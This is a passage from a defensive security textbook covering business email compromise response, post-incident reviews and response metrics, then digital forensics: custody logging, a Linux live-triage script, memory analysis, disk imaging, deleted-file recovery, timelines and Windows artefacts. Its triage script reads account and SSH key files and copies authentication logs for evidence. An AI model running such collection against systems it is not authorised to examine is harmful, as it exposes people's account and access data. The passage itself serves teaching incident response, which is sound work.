2. **Remove persistence**: inbox rules (attackers create rules that hide replies from the victim, often moving messages containing words like "invoice" or "payment" to an obscure folder), mail forwarding to external addresses, delegated mailbox access and malicious OAuth application consents.
3. **Investigate**: sign-in logs (locations, IP addresses, user agents, legacy protocols), mailbox audit logs (which messages the attacker read, sent or deleted) and messages sent to customers or suppliers.
4. **Stop the money**: contact your bank immediately to recall any fraudulent transfers (speed matters: recovery chances drop sharply after a day or two) and warn customers and suppliers who received messages from the compromised account.
5. **Notify**: if the attacker could read personal data in the mailbox, assess notification duties with legal counsel.
6. **Prevent**: phishing-resistant MFA, blocking external forwarding by default, alerts on new inbox rules, and a payment process that verifies bank detail changes by phone using a known number.

### 13.7 Lessons learned

The post-incident review is where an organisation actually gets better. Hold it within two weeks while memories are fresh, for every SEV1 and SEV2 incident and a sample of smaller ones.

Run it **blameless**: the aim is to find why the system (technology, process, training) allowed the incident, not who to punish. People who fear blame hide information, and the next incident goes worse. Ask:

- What happened, in timeline form?
- How was it detected, and how could we have detected it sooner?
- What went well in the response, and what slowed us down?
- Which controls failed or were missing, and why?
- What will we change, who owns each action, and by when?

The output is a short report and a list of **actions with owners and dates** that is tracked to completion. Common actions are new detections, hardening, closing logging gaps, updated playbooks, training and investment cases. Share a sanitised version widely; other teams learn from it too.

### 13.8 Measuring response

Track a few metrics across incidents to see whether you are improving. Dwell time and the times to detect, contain and recover come straight from the incident register if responders record the key timestamps. This script calculates them:

```python
#!/usr/bin/env python3
"""ir_metrics.py: dwell time, time to detect, contain and recover from an incident register."""
import csv
import statistics
import sys
from datetime import datetime


def hours(a, b):
    return (datetime.fromisoformat(b) - datetime.fromisoformat(a)).total_seconds() / 3600


def fmt(h):
    return f"{h:6.1f} h" if h < 48 else f"{h / 24:6.1f} d"


def main(path):
    with open(path, newline="") as f:
        rows = list(csv.DictReader(f))
    print(f"{'incident':<14}{'sev':<6}{'detect':>9}{'contain':>9}{'recover':>9}  detected by")
    detect, contain, recover = [], [], []
    for r in rows:
        d = hours(r["first_malicious"], r["detected"])
        c = hours(r["detected"], r["contained"])
        v = hours(r["contained"], r["recovered"])
        detect.append(d)
        contain.append(c)
        recover.append(v)
        print(f"{r['id']:<14}{r['severity']:<6}{fmt(d):>9}{fmt(c):>9}{fmt(v):>9}  {r['detected_by']}")
    print(f"\n{'median':<20}{fmt(statistics.median(detect)):>9}{fmt(statistics.median(contain)):>9}"
          f"{fmt(statistics.median(recover)):>9}")
    print(f"{'mean':<20}{fmt(statistics.mean(detect)):>9}{fmt(statistics.mean(contain)):>9}"
          f"{fmt(statistics.mean(recover)):>9}")


if __name__ == "__main__":
    main(sys.argv[1])
```

For a year's register of six incidents:

```text
$ python3 ir_metrics.py incidents.csv
incident      sev      detect  contain  recover  detected by
IR-2026-0102  SEV3      0.5 h    0.4 h    1.9 h  user report
IR-2026-0117  SEV3      0.0 h    0.1 h   20.5 h  EDR alert
IR-2026-0125  SEV2     14.4 d    1.5 h   43.0 h  customer
IR-2026-0131  SEV2      2.5 d    1.5 h    2.3 d  threat hunt
IR-2026-0140  SEV1      1.8 h    1.5 h    2.6 d  SIEM correlation
IR-2026-0147  SEV1      0.5 h    0.4 h    7.0 h  SIEM alert

median                  1.1 h    1.0 h   31.8 h
mean                    2.8 d    0.9 h   31.6 h
```

Read the numbers with care. The median time to detect is about an hour, but the mean is almost three days, pulled up by two incidents: a BEC found by a customer after two weeks and a web shell found by a threat hunt after two and a half days. Those two are the story: neither was caught by an automated detection. Detections for new inbox rules and for web server processes spawning shells would be the most valuable actions. Report medians alongside means, and always look at the outliers.

### Key points

- Decide deliberately between immediate containment and brief observation; contain immediately when data, safety or administrator access is at risk.
- Prefer containment that keeps systems running for evidence collection, and contain the whole attack in one coordinated action.
- Rebuild rather than clean systems an attacker controlled; reset credentials after removing persistence, including KRBTGT twice after domain compromise.
- Restore from backups that predate the intrusion, verify integrity before reconnecting, and monitor closely afterwards.
- Treat ransomware as a full compromise with likely data theft; protect backups first.
- For BEC, remove inbox rules, forwarding and OAuth grants, and call the bank immediately.
- Run blameless reviews with owned, dated actions, and track dwell time and response times, looking hard at outliers.

### Exercises

1. **(E)** Why is powering off a compromised machine usually the wrong first move?
2. **(E)** Why must you remove an attacker's persistence before resetting the passwords they stole?
3. **(M)** Modify `quarantine.nft` so the quarantined host can still reach the internal DNS resolver (10.0.20.53) for name resolution, and explain the risk this adds.
4. **(M)** Extend `verify_restore.py` with an `--ignore` option that takes glob patterns (for example `cache/*` or `*.log`) for files that legitimately change, and test it.
5. **(M)** Add three more incidents to `incidents.csv` and a `root_cause` column, and extend `ir_metrics.py` to print the median time to detect grouped by `detected_by`. What does the grouping tell you about your detection sources?
6. **(H)** Run a tabletop exercise (alone or with colleagues) for the ransomware playbook in Section 13.5, using a scenario where the backup server was also encrypted. Record every decision point, who would make it and what information they would need.


## Chapter 14. Digital Forensics Basics

Incident response asks "what happened, and how do we stop it?" Digital forensics answers the detailed questions underneath: which program ran, when, under which account, which files were touched, what left the network. Done properly, its findings can also stand up to scrutiny from a regulator, an insurer or a court. This chapter teaches the habits and core techniques every defender needs: handling evidence so it stays trustworthy, collecting volatile data in the right order, imaging disks without corrupting the copy, recovering deleted files, building timelines and knowing which artefacts answer which questions. Deep specialisms such as mobile, malware reverse engineering and court testimony are beyond one chapter; the aim is to make you safe and useful in the first days of an investigation and to know when to call specialists.

### 14.1 What makes evidence trustworthy

Forensic work rests on three principles:

- **Preserve before you analyse.** Collect evidence in a way that changes the original as little as possible, and work on copies.
- **Prove integrity.** Hash every item when you acquire it (SHA-256 is the usual choice) and show later that the copy you analysed has the same hash.
- **Document everything.** Who collected what, when, how, with which tools, and every hand-over since. Notes made at the time carry far more weight than recollections.

Not every investigation ends in court, but you rarely know at the start which ones will. If there is any chance of legal action, employee discipline or law enforcement involvement, involve legal counsel early and consider an external forensic firm; evidence handled casually in the first hours cannot be repaired later. If an investigation concerns an employee, follow your HR and legal process and the privacy laws that apply, and look only at what the investigation needs.

### 14.2 Order of volatility

Some evidence disappears in seconds, some lasts years. RFC 3227, *Guidelines for Evidence Collection and Archiving*, sets out the principle: collect the most volatile evidence first.

| Order | Evidence | Typical lifetime |
| --- | --- | --- |
| 1 | CPU registers and cache | Nanoseconds |
| 2 | Routing table, ARP cache, process table, kernel statistics, memory | Seconds to minutes; lost at power-off |
| 3 | Temporary file systems | Until reboot or cleanup |
| 4 | Disk | Days to years, but overwritten by normal use |
| 5 | Remote logging and monitoring data | As long as retention allows |
| 6 | Physical configuration and network topology | Months |
| 7 | Archival media and backups | Years |

In practice, for a live compromised machine: record the time and clock offset, capture memory, collect live system state (processes, connections, logged-on users), then image the disk or take a snapshot, then gather logs from central systems. Remember that every command you run on a live system changes it slightly (it loads into memory, may update access times and adds to shell history). Accept that, minimise it, and write down what you ran. Running a collection tool from your own trusted media, rather than the suspect machine's binaries, reduces both the changes and the risk that a rootkit lies to you.

### 14.3 Chain of custody

The **chain of custody** is the documented, unbroken history of each evidence item: what it is, who collected it, where it has been stored and every person who has handled it since. Gaps invite the question "could it have been altered?".

Good practice:

- Give each item a unique identifier (for example `EV-001`) and label the physical item, its bag and its image files with it.
- Record make, model and serial numbers of physical media, the time collected, where it was found and by whom.
- Seal physical items in tamper-evident bags and store them in a locked, access-logged location.
- Use a **hardware write blocker** when connecting original disks to an analysis machine, so the operating system cannot write to them.
- Analyse **working copies** only, verifying their hash against the acquisition hash before you start and when you finish.
- Record every transfer, with the time and both people's names.

Most organisations keep custody records on signed paper forms or in a case management system. A digital log is a useful supplement. This script keeps an append-only CSV log in which every entry records the item's hash and also a hash of the previous entry, so a later edit of an earlier entry is detectable:

```python
#!/usr/bin/env python3
"""custody.py: an append-only chain-of-custody log with hash chaining.

Every entry records who did what to which evidence item, when, and the item's SHA-256.
Each row also stores a hash of the previous row, so editing or deleting an earlier row
is detectable. This supports, but does not replace, your signed paper or case-system record.

    custody.py add LOG ITEM ACTION PERSON NOTE [FILE]   record an action (hashes FILE if given)
    custody.py verify LOG [ITEM FILE]                   check the chain, and optionally a file's hash
    custody.py show LOG ITEM                            print an item's history
"""
import csv
import hashlib
import os
import sys
from datetime import datetime, timezone

FIELDS = ["seq", "utc", "item", "action", "person", "note", "sha256", "prev_row_sha256"]


def file_sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for block in iter(lambda: f.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


def row_sha256(row):
    return hashlib.sha256("|".join(row[k] for k in FIELDS).encode()).hexdigest()


def read(log):
    if not os.path.exists(log):
        return []
    with open(log, newline="") as f:
        return list(csv.DictReader(f))


def add(log, item, action, person, note, path=None):
    rows = read(log)
    row = {
        "seq": str(len(rows) + 1),
        "utc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "item": item, "action": action, "person": person, "note": note,
        "sha256": file_sha256(path) if path else "",
        "prev_row_sha256": row_sha256(rows[-1]) if rows else "0" * 64,
    }
    new = not rows
    with open(log, "a", newline="") as f:
        w = csv.DictWriter(f, fieldnames=FIELDS)
        if new:
            w.writeheader()
        w.writerow(row)
    print(f"#{row['seq']} {row['utc']} {item} {action} by {person}" +
          (f" sha256={row['sha256'][:16]}..." if row["sha256"] else ""))


def verify(log, item=None, path=None):
    rows, ok = read(log), True
    for prev, row in zip([None] + rows, rows):
        expected = row_sha256(prev) if prev else "0" * 64
        if row["prev_row_sha256"] != expected:
            print(f"CHAIN BROKEN at entry #{row['seq']}: an earlier entry was changed or removed")
            ok = False
    print(f"chain: {len(rows)} entries " + ("intact" if ok else "NOT intact"))
    if item and path:
        recorded = [r["sha256"] for r in rows if r["item"] == item and r["sha256"]]
        now = file_sha256(path)
        if not recorded:
            print(f"{item}: no hash recorded")
            ok = False
        elif now == recorded[0]:
            print(f"{item}: hash matches the acquisition hash ({now[:16]}...)")
        else:
            print(f"{item}: HASH MISMATCH (acquired {recorded[0][:16]}..., now {now[:16]}...)")
            ok = False
    sys.exit(0 if ok else 1)


def show(log, item):
    for r in read(log):
        if r["item"] == item:
            print(f"#{r['seq']:<3}{r['utc']}  {r['action']:<12}{r['person']:<10}{r['note']}")


if __name__ == "__main__":
    cmd, args = sys.argv[1], sys.argv[2:]
    {"add": add, "verify": verify, "show": show}[cmd](*args)
```

Recording an acquisition, a transfer and the creation of a working copy, then checking the working copy before analysis:

```text
$ python3 custody.py add custody.csv EV-001 acquired "J. Okafor" "dd image of USB stick, serial on bag label" evidence-001.dd
#1 2026-12-23T03:01:52Z EV-001 acquired by J. Okafor sha256=8ad321d112178df9...
$ python3 custody.py add custody.csv EV-001 transferred "J. Okafor" "to evidence locker 3, received by M. Silva"
#2 2026-12-23T03:01:53Z EV-001 transferred by J. Okafor
$ python3 custody.py add custody.csv EV-001 copied "M. Silva" "working copy made for analysis" work-copy.dd
#3 2026-12-23T03:01:53Z EV-001 copied by M. Silva sha256=8ad321d112178df9...
$ python3 custody.py verify custody.csv EV-001 work-copy.dd
chain: 3 entries intact
EV-001: hash matches the acquisition hash (8ad321d112178df9...)
$ python3 custody.py show custody.csv EV-001
#1  2026-12-23T03:01:52Z  acquired    J. Okafor dd image of USB stick, serial on bag label
#2  2026-12-23T03:01:53Z  transferred J. Okafor to evidence locker 3, received by M. Silva
#3  2026-12-23T03:01:53Z  copied      M. Silva  working copy made for analysis
```

If someone later edits an entry (here, changing the locker number in entry 2), the chain no longer verifies:

```text
$ python3 custody.py verify custody.csv   # after someone edited entry 2
CHAIN BROKEN at entry #3: an earlier entry was changed or removed
chain: 3 entries NOT intact
exit 1
```

and if the working copy changes, the hash comparison catches it:

```text
$ python3 custody.py verify custody.csv EV-001 work-copy.dd   # after the copy changed
chain: 3 entries intact
EV-001: HASH MISMATCH (acquired 8ad321d112178df9..., now 177e499300b98566...)
exit 1
```

Hash chaining is tamper-*evident*, not tamper-*proof*: someone with write access could edit an entry and recompute every later hash, and an edit to the newest entry has no successor to expose it. Record the hash of the latest entry somewhere the editor cannot reach, such as the case ticket, at each hand-over (Exercise 6 explores this).

### 14.4 Live triage on Linux

When you cannot take a full memory image, or as a quick first pass across many machines, a **triage collection** gathers the most useful volatile and system data in a few seconds. Mature tools exist for this (Velociraptor, which can collect from thousands of endpoints, and UAC, the Unix-like Artifacts Collector, are both free), but writing a small collector teaches you what matters and why. This script collects in order of volatility, logs every command with its time and exit code, and hashes all outputs:

```bash
#!/bin/bash
# linux_triage.sh: collect volatile and key system data from a live Linux host, most volatile first.
# Run as root from trusted media, writing to external media:  sudo ./linux_triage.sh /media/ir-usb CASE-042
# Uses only standard tools; records every command, its start time and a SHA-256 of each output.
set -u
OUT_ROOT=${1:?usage: $0 <output-dir> <case-id>}
CASE=${2:?usage: $0 <output-dir> <case-id>}
HOST=$(hostname)
DIR="$OUT_ROOT/${CASE}_${HOST}_$(date -u +%Y%m%dT%H%M%SZ)"
mkdir -p "$DIR" || exit 1
LOG="$DIR/collection.log"
export LC_ALL=C

log() { printf '%s %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$*" >> "$LOG"; }

# run <output-name> <command...>: save stdout and stderr, log the command and its exit code
run() {
    local name=$1; shift
    log "START $name: $*"
    "$@" > "$DIR/$name" 2> "$DIR/$name.err"
    log "END   $name: exit $?"
    [ -s "$DIR/$name.err" ] || rm -f "$DIR/$name.err"
}

log "case=$CASE host=$HOST collector=$(id -un) script_sha256=$(sha256sum "$0" | cut -d' ' -f1)"

# 1. Clock and system state (record the clock first so every other time can be corrected)
run 01_date.txt          date -u '+%Y-%m-%dT%H:%M:%S.%NZ'
run 02_uptime.txt        uptime
run 03_who.txt           who -a
# 2. Network state: changes from second to second
run 10_sockets.txt       ss -tunap
run 11_ip_addr.txt       ip addr show
run 12_routes.txt        ip route show
run 13_neighbours.txt    ip neigh show
# 3. Processes
run 20_ps.txt            ps -eo pid,ppid,user,lstart,etimes,stat,cmd --sort=pid
run 21_ps_tree.txt       ps -ejH
run 22_proc_exe.txt      bash -c 'for p in /proc/[0-9]*; do printf "%s %s\n" "${p#/proc/}" "$(readlink "$p/exe" 2>/dev/null)"; done'
run 23_deleted_exe.txt   bash -c 'ls -l /proc/[0-9]*/exe 2>/dev/null | grep "(deleted)"'
run 24_open_files.txt    bash -c 'command -v lsof >/dev/null && lsof -nP || echo "lsof not installed"'
# 4. Kernel and mounts
run 30_modules.txt       cat /proc/modules
run 31_mounts.txt        cat /proc/mounts
run 32_kernel.txt        uname -a
# 5. Persistence locations and accounts (less volatile)
run 40_systemd_units.txt systemctl list-unit-files --type=service --state=enabled --no-pager
run 41_cron.txt          bash -c 'ls -la /etc/cron* /var/spool/cron 2>/dev/null; cat /etc/crontab 2>/dev/null'
run 42_passwd.txt        cat /etc/passwd
run 43_ssh_keys.txt      bash -c 'for f in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do [ -f "$f" ] && { echo "== $f"; cat "$f"; }; done; true'
run 44_last.txt          bash -c 'last -Fw 2>/dev/null | head -200'
run 45_recent_etc.txt    find /etc -xdev -type f -mtime -7 -printf '%TY-%Tm-%Td %TH:%TM %p\n'
# 6. Logs (copy, do not read in place)
run 50_logs.tar.gz       tar -C /var/log -czf - --ignore-failed-read auth.log syslog secure messages audit journal

# Hash every output so later copies can be verified. The log is still being written, so it is
# hashed last and its hash, with that of SHA256SUMS, is printed for the responder's evidence log.
log "DONE outputs=$(ls "$DIR" | grep -vc '^collection.log$')"
( cd "$DIR" && sha256sum -- $(ls | grep -v '^collection.log$') > SHA256SUMS )
echo "output:     $DIR"
echo "SHA256SUMS: $(sha256sum "$DIR/SHA256SUMS" | cut -d' ' -f1)"
echo "log:        $(sha256sum "$LOG" | cut -d' ' -f1)"
```

Run on the test virtual machine, writing to a USB stick mounted at `/media/ir-usb` (the run took under a second):

```text
$ sudo ./linux_triage.sh /media/ir-usb CASE-042
output:     /media/ir-usb/CASE-042_vm_20261223T030122Z
SHA256SUMS: da06c0a0425e764ca630aafb03831e633467c18f62826c7ba8c0c1c00ab6370b
log:        f80abfe22d13604fc3b2f93305edfa0399433775dddad3b96cb89f41e8a69b5e
```

```text
$ cd /media/ir-usb/CASE-042_vm_20261223T030122Z && ls
01_date.txt	02_uptime.txt	03_who.txt	10_sockets.txt
11_ip_addr.txt	12_routes.txt	13_neighbours.txt	20_ps.txt
21_ps_tree.txt	22_proc_exe.txt	23_deleted_exe.txt	24_open_files.txt
24_open_files.txt.err	30_modules.txt	30_modules.txt.err	31_mounts.txt
32_kernel.txt	40_systemd_units.txt	41_cron.txt	42_passwd.txt
43_ssh_keys.txt	44_last.txt	45_recent_etc.txt	50_logs.tar.gz
50_logs.tar.gz.err	SHA256SUMS	collection.log	
$ sha256sum -c SHA256SUMS | tail -3
45_recent_etc.txt: OK
50_logs.tar.gz: OK
50_logs.tar.gz.err: OK
```

Notes on what it collects and why:

- **`01_date.txt` first.** Every timestamp in your investigation depends on knowing how the machine's clock relates to real time. Compare it with a trusted clock and record the offset.
- **`10_sockets.txt`** (from `ss -tunap`) shows connections and which process owns each; an unexpected outbound connection to an unfamiliar address is often the first strong lead.
- **`22_proc_exe.txt` and `23_deleted_exe.txt`** list each process's executable. Malware often deletes its own file after starting, or runs from an in-memory file (`memfd`), so a process whose executable shows as `(deleted)` deserves a close look. On the test machine this check found one such process; we confirmed it belonged to the test environment's own tooling, which is exactly the verification step you would do on a real system.
- **`.err` files** keep error output rather than discarding it, so you know when something could not be collected. On the test machine `/proc/modules` did not exist (the virtual machine's kernel does not expose loadable modules) and several log files were absent; both facts are recorded rather than silently missing.
- **Logs are copied as an archive**, not read in place, and the log directory archive is hashed with everything else.
- The script's own SHA-256 goes in the first log line, so you can show exactly which version of the collector ran.

Two cautions. A kernel rootkit can hide processes and connections from these tools, which is why memory analysis (next section) and network evidence (Chapter 7) matter. And the output contains sensitive data, such as account lists, command lines that may include secrets, and logs: store it like any other evidence.

### 14.5 Memory forensics

Memory holds what disks often do not: running and recently ended processes, network connections, command lines, injected code, decrypted data, encryption keys and fileless malware that never touched the disk.

**Acquisition.** Use a dedicated tool run from external media: WinPmem or Magnet RAM Capture for Windows, and AVML (Microsoft's Acquire Volatile Memory for Linux) or LiME for Linux. Many EDR products can also capture memory remotely. Write the image to external storage or a network share, never to the suspect disk, and hash it straight away. Expect the image to be the size of the machine's RAM. For virtual machines, the hypervisor can often save memory with a snapshot or suspend file, which avoids running anything inside the guest; for cloud instances, check what your provider offers.

**Analysis with Volatility 3.** Volatility is the standard open-source memory analysis framework. The commands below use plugin names checked against Volatility 3 version 2.28.2; we did not analyse a real memory image for this book, so no output is shown. A typical Windows workflow:

```text
vol -f mem.raw windows.info                    # confirm the operating system version and capture time
vol -f mem.raw windows.pslist                  # processes from the kernel's active process list
vol -f mem.raw windows.psscan                  # processes found by scanning memory, including hidden or ended ones
vol -f mem.raw windows.pstree                  # parent-child relationships
vol -f mem.raw windows.cmdline                 # command line of each process
vol -f mem.raw windows.netscan                 # network connections and listening sockets
vol -f mem.raw windows.malware.malfind         # memory regions that look like injected code
vol -f mem.raw windows.dlllist --pid 4412      # libraries loaded by one process
vol -f mem.raw windows.svcscan                 # services, including ones an attacker installed
```

In version 2.28 the older name `windows.malfind` still works but is deprecated in favour of `windows.malware.malfind`; check `vol -h` for the names in your version. For Linux images, Volatility needs a symbol table matching the exact kernel (built with the `dwarf2json` tool from the kernel's debug symbols); the equivalent plugins include `linux.pslist`, `linux.pstree`, `linux.psaux`, `linux.sockstat`, `linux.bash` (recovers shell history from memory) and `linux.malware.malfind`.

What to look for:

- A process present in `psscan` but missing from `pslist` (hidden by a rootkit, or ended recently).
- Wrong parents: `winword.exe` spawning `powershell.exe`, or `lsass.exe` with an unexpected parent (Chapter 6).
- System process names in the wrong place, such as `svchost.exe` outside `C:\Windows\System32`, or slight misspellings like `scvhost.exe`.
- Encoded or obfuscated command lines.
- Connections to addresses that do not belong, especially from processes that normally make none.
- `malfind` hits: memory that is both writable and executable and contains code, in a process that should not have it. Expect some false positives from software such as browsers and .NET applications that generate code at run time.

### 14.6 Disk imaging

A forensic image is a bit-for-bit copy of a whole device, including unallocated space where deleted data lives, not a copy of the files.

- **Formats.** A *raw* image (often `.dd` or `.raw`) is an exact byte copy, readable by every tool. The *Expert Witness Format* (`.E01`) used by many forensic suites adds compression, embedded case metadata and hashes. Tools such as FTK Imager, `ewfacquire` from libewf, and `dc3dd` produce these with hashing built in.
- **Write blockers.** Connect original disks through a hardware write blocker. On Linux, also make sure nothing mounts the device automatically.
- **Hash the source and the image** and confirm they match.
- **Damaged disks** need `ddrescue`, which copies the good areas first and retries bad ones, keeping a map of what it could not read.
- **Encryption.** If a disk uses BitLocker, FileVault or LUKS, a powered-off image is unreadable without the key. If the machine is running and unlocked, capture memory and consider a live logical copy of key data before shutting down; find out whether recovery keys are escrowed (for example in Active Directory or Entra ID).
- **Cloud.** Take a snapshot of the instance's volumes, copy or share it to a dedicated forensic account, and analyse a volume created from it there (Chapter 11). Record the snapshot identifiers and hashes as evidence items.

**Worked example: a classic imaging mistake.** The image for this chapter is a small FAT32 "USB stick" built by a script (`make_image.sh`, listed in Appendix D) with three files, one of which was deleted. Imaging it with a command that appears in many online guides:

```text
$ sha256sum usb.img
8ad321d112178df9dc72dc7c26be7447bca6239e4448bd34ff6e4dffb5a8b510  usb.img
$ dd if=usb.img of=evidence-001.dd bs=4M conv=noerror,sync status=none
$ sha256sum evidence-001.dd
ea2636d0c9721f039e38b4c7349fe72b5cbe18947be520ea3d445d8157b3f01d  evidence-001.dd
$ ls -l usb.img evidence-001.dd
37748736  evidence-001.dd
35651584  usb.img
```

The hashes differ, and the copy is 2 MiB larger than the original. The option `conv=noerror,sync` tells `dd` to keep going past read errors and pad each short or failed read with zeros *to the full block size*. With a 4 MiB block size and a 34 MiB device, the final read was only 2 MiB, so `dd` padded it with 2 MiB of zeros. The image is not a faithful copy, and any examiner checking hashes would rightly reject it. The fix is to use a block size that evenly divides the device, the 512-byte sector size being the safe choice when you use `conv=sync`, or better, a tool built for forensic imaging that hashes as it copies:

```text
$ dd if=usb.img of=evidence-001.dd bs=512 conv=noerror,sync status=none
$ sha256sum usb.img evidence-001.dd
8ad321d112178df9dc72dc7c26be7447bca6239e4448bd34ff6e4dffb5a8b510  usb.img
8ad321d112178df9dc72dc7c26be7447bca6239e4448bd34ff6e4dffb5a8b510  evidence-001.dd
```

The hashes now match. The lesson generalises: always verify the image hash against the source, even when you used a command you trust.

### 14.7 File system analysis and deleted files

When a file is deleted, most file systems only mark its directory entry and its space as free; the data stays until something overwrites it. The Sleuth Kit, a free command-line toolkit (and the engine behind the Autopsy graphical tool), reads file systems directly from an image, including deleted entries.

`fsstat` describes the file system and `fls` lists files, marking deleted ones with an asterisk:

```text
$ fsstat evidence-001.dd | sed -n 3,7p
File System Type: FAT32

OEM Name: mkfs.fat
Volume ID: 0x4e2a77c1
Volume Label (Boot Sector): EVIDENCE   
$ fls -r -p evidence-001.dd
r/r 3:	EVIDENCE    (Volume Label Entry)
d/d 4:	export
r/r * 22:	export/customers.csv
r/r 5:	budget.txt
r/r 6:	notes.txt
v/v 1096451:	$MBR
v/v 1096452:	$FAT1
v/v 1096453:	$FAT2
V/V 1096454:	$OrphanFiles
```

Entry 22, `export/customers.csv`, is deleted. `istat` shows its metadata and `icat` extracts its contents (`-r` asks it to recover a deleted file):

```text
$ istat evidence-001.dd 22
Directory Entry: 22
Not Allocated
File Attributes: File, Archive
Size: 60
Name: _USTOM~1.CSV

Directory Entry Times:
Written:	2026-12-21 23:47:30 (UTC)
Accessed:	2026-12-21 00:00:00 (UTC)
Created:	2026-12-21 23:47:30 (UTC)

Sectors:
1108 
$ icat -r evidence-001.dd 22 > recovered_customers.csv
$ cat recovered_customers.csv
customer_id,email
1001,ana@example.com
1002,ben@example.com
$ sha256sum recovered_customers.csv
f3fe02f71200a4749d82fb9c02a065227eb485c379ad11baccab65faa25ef724  recovered_customers.csv
```

The recovered file has the same SHA-256 as the original that was placed on the image, so it was recovered intact. Note the short name `_USTOM~1.CSV`: FAT marks a deleted entry by overwriting the first character of its short name, so the original first letter is lost there; `fls` recovered the full name from the separate long-file-name entry.

Recovery is not always this clean. Space can be overwritten by later files; solid-state drives often erase freed blocks soon after deletion (the TRIM command), so deleted data on SSDs frequently cannot be recovered; and file systems such as ext4 clear the pointers to a deleted file's data, so tools must fall back on *carving*, searching raw space for file headers and footers (PhotoRec is a free carving tool).

### 14.8 Timelines

A timeline puts every timestamped event in order and is often the single most useful product of an investigation (Chapter 12 built one from logs). File system timestamps add the activity on the disk itself. The Sleuth Kit's `fls -m` writes a *body file* of every file's timestamps, and `mactime` turns it into a sorted timeline:

```text
$ fls -r -m / evidence-001.dd > body.txt
$ mactime -b body.txt -d -z UTC 2019-01-01 | cut -d, -f1-3,8
Date,Size,Type,File Name
Mon Dec 14 2026 00:00:00,40,.a..,"/budget.txt"
Mon Dec 14 2026 16:20:10,40,m..b,"/budget.txt"
Fri Dec 18 2026 00:00:00,36,.a..,"/notes.txt"
Fri Dec 18 2026 09:05:42,36,m..b,"/notes.txt"
Mon Dec 21 2026 00:00:00,60,.a..,"/export/customers.csv (deleted)"
Mon Dec 21 2026 23:47:30,60,m..b,"/export/customers.csv (deleted)"
Wed Dec 23 2026 00:00:00,0,.a..,"/EVIDENCE    (Volume Label Entry)"
Wed Dec 23 2026 00:00:00,512,.a..,"/export"
Wed Dec 23 2026 03:00:16,0,m..b,"/EVIDENCE    (Volume Label Entry)"
Wed Dec 23 2026 03:00:16,512,m..b,"/export"
```

The date argument to `mactime` limits output to entries after 1 January 2019, which hides fields FAT does not record (they would show as a zero date). The type column uses `m` (modified), `a` (accessed), `c` (metadata changed) and `b` (born, or created). Read it as a story: a budget file last modified on 14 December, notes on 18 December, and late on 21 December, at 23:47, a customer list was written to an `export` folder and later deleted. A late-night export of customer data that someone then deleted is exactly the kind of event an investigator follows up, with questions such as whose computer the stick was used in and what the logs show at that time. (The folder and volume label show the time the lab image was built.)

**Understand your timestamps before you trust them:**

- **FAT** stores times in local time with no time zone, records modification times to 2 seconds, keeps only the *date* of last access (hence the midnight access times above), and has no metadata-change time at all.
- **NTFS** keeps two sets of timestamps per file, in the `$STANDARD_INFORMATION` and `$FILE_NAME` attributes. Common "timestomping" tools change only the first, so a `$STANDARD_INFORMATION` time earlier than the `$FILE_NAME` time is a classic sign of tampering.
- **Copying and extracting** files can preserve, reset or copy times depending on the tool. In the lab image, the tool that wrote the files copied their modification times and set creation times to match.
- **Access times** are often disabled or updated lazily for performance (Linux's default `relatime` updates them at most once a day unless the file changed).

For a whole system, a **super timeline** merges file system times with event logs, browser history, registry keys and many other sources. The free tool plaso does this: `log2timeline.py` extracts events from an image into a storage file and `psort.py` filters and exports them. Super timelines are huge, so filter to the window your log timeline identified.

### 14.9 Windows artefacts that answer common questions

Windows records a remarkable amount of activity. The table lists artefacts worth knowing, by the question they help answer. Eric Zimmerman's free tools (such as PECmd, AmcacheParser, AppCompatCacheParser, MFTECmd and EvtxECmd) parse most of them, and KAPE or Velociraptor can collect them quickly. None of this was run for the book, because the test machine was Linux.

| Question | Artefacts | Notes |
| --- | --- | --- |
| Did a program run, and when? | Prefetch (`C:\Windows\Prefetch`), Amcache (`C:\Windows\AppCompat\Programs\Amcache.hve`), Security event 4688 and Sysmon event 1 | Prefetch is often disabled on servers; Amcache records program details and hashes |
| Was a program present? | AppCompatCache (Shimcache) in the SYSTEM registry hive | On modern Windows, presence in Shimcache alone does not prove execution |
| What persisted? | Run and RunOnce registry keys, services (System event 7045), scheduled tasks (Security event 4698), WMI subscriptions (Sysmon 19 to 21) | Compare with a clean baseline |
| Who logged on, and how? | Security events 4624, 4625, 4648, 4672; RDP logs | Logon type tells you interactive, network or remote desktop |
| Which files and folders did a user open? | LNK files and Jump Lists in the user's Recent folder, ShellBags in the user's registry | Survive even after the target file is deleted |
| What did PowerShell run? | PowerShell Operational log event 4104 (script block logging), PSReadLine history file per user | Script block logging must be enabled (Chapter 5) |
| What changed on the disk? | `$MFT`, the USN change journal (`$Extend\$UsnJrnl:$J`), Volume Shadow Copies | The USN journal records file creation, renames and deletions |
| Which applications used the network, and how much? | SRUM database (`C:\Windows\System32\sru\SRUDB.dat`) | Roughly the last month of per-application data usage; useful for exfiltration questions |
| Were logs cleared? | Security event 1102, System event 104 | Clearing itself is logged |

### 14.10 Writing up findings

A forensic report must let someone else check your work. Include: the questions you were asked; the evidence items with their identifiers and hashes; the tools and versions used; what you did, step by step; your findings, each linked to the evidence that supports it; and your conclusions, clearly separated from facts. Say how confident you are and what you could not determine. Avoid overstatement: "the file was created on the stick at 23:47 UTC on 21 December" is a fact you can support; "the employee stole the customer list" is a conclusion that needs much more evidence (who used the computer, whether the export was authorised). Keep the report and its supporting notes with the case, because you may be asked about them months later.

### Key points

- Preserve first, prove integrity with hashes, and document every step and hand-over.
- Collect the most volatile evidence first: clock, memory, live state, then disk, then central logs.
- Run collection tools from trusted media, write output off the suspect system, and record errors instead of discarding them.
- Memory analysis with Volatility reveals hidden processes, injected code and connections that disk analysis misses.
- Always verify an image's hash against its source; a common `dd` option silently padded our first image.
- Deleted files can often be recovered from images, though SSD TRIM and modern file systems limit this.
- Timelines turn thousands of timestamps into a story, but each file system and tool records time differently.
- Separate facts from conclusions in your report, and say what you could not determine.

### Exercises

1. **(E)** Put these in the order you would collect them from a running, compromised server, and justify the order: the disk, the firewall's logs on the central log server, the list of network connections, a memory image, the system clock.
2. **(E)** Why should you avoid running the suspect machine's own `ps` and `netstat` binaries when you can?
3. **(M)** Run `make_image.sh`, then image it with `dd bs=4M` *without* `conv=noerror,sync`. Do the hashes match? Explain why, and when you would still want `noerror,sync`.
